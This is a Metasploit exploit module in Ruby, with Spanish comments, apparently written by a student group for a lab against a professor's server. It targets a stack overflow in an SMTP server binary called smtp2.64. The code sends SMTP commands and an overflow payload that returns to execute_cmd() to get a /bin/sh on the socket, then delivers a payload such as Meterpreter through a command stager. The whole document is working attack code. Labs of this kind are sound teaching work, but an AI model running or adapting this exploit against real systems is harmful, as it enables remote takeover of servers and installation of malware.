
# Desbordamiento de pila en read_data(): un scanf("%s") sin limite sobre un
# buffer de 384 bytes permite sobrescribir la direccion de retorno
# (desplazamiento 392). Se retorna a execute_cmd() @ 0x401b86, que ejecuta
# system("/bin/sh"), por lo que obtenemos una shell sobre el socket. El command
# stager usa esa shell para entregar el payload (p. ej. Meterpreter).

class MetasploitModule < Msf::Exploit::Remote
  Rank = ExcellentRanking

  include Msf::Exploit::Remote::Tcp
  include Msf::Exploit::CmdStager

  def initialize(info = {})
    super(update_info(info,
      'Name'        => 'smtp2.64 desbordamiento de pila (ret2execute_cmd)',
      'Description' => %q{
        Desbordamiento de pila en el servidor SMTP smtp2.64. Se sobrescribe la
        direccion de retorno (desplazamiento 392) y se retorna a execute_cmd(),
        que ejecuta system("/bin/sh"). Soporta cualquier payload Linux x64
        mediante command stager (validado con Meterpreter).
      },
      'Author'      => ['Grupo 13 - Alvaro Mugica Garcia'],
      'License'     => MSF_LICENSE,
      'Platform'    => 'linux',
      'Arch'        => [ARCH_X64],
      'Targets'     => [
        ['smtp2.64.bin (Linux x86_64)',
         {
           'desplazamiento' => 392,          # 384 (buffer) + 8 (rbp guardado)
           'gadget_ret'     => 0x401016,     # ret -> alinea la pila a 16 bytes
           'execute_cmd'    => 0x401b86       # execute_cmd() -> system("/bin/sh")
         }]
      ],
      'DefaultTarget' => 0
    ))

    # Servidor del profesor: 10.6.31.40, puerto 42XX (XX = grupo 13 -> 4213)
    register_options([ Opt::RPORT(4213) ])
  end

  # El command stager llama aqui con cada comando: lo enviamos a la /bin/sh.
  def execute_command(comando, _opts = {})
    sock.put(comando + "\n")
  end

  def exploit
    connect

    # Secuencia SMTP hasta llegar al scanf vulnerable de read_data()
    sock.put("MAIL FROM: <a@a.es>\n")
    sock.put("RCPT TO: <b@b.es>\n")
    sock.put("DATA\n")
    sock.put("x\n")

    # Payload: "." + \x00 (para que strcmp(buf, ".") salga del bucle) + relleno
    # + gadget ret (alinea la pila) + execute_cmd()
    desbordamiento = "." + "\x00" + "A" * (target['desplazamiento'] - 2)
    desbordamiento << [target['gadget_ret'], target['execute_cmd']].pack('Q<Q<')

    print_status('Enviando desbordamiento y abriendo la shell')
    sock.put(desbordamiento + "\n")
    sleep(1)

    # Ya hay una /bin/sh en el socket: entregamos el payload elegido
    print_status('Entregando el payload con el command stager')
    execute_cmdstager(flavor: :printf)

    handler
    disconnect
  end
end
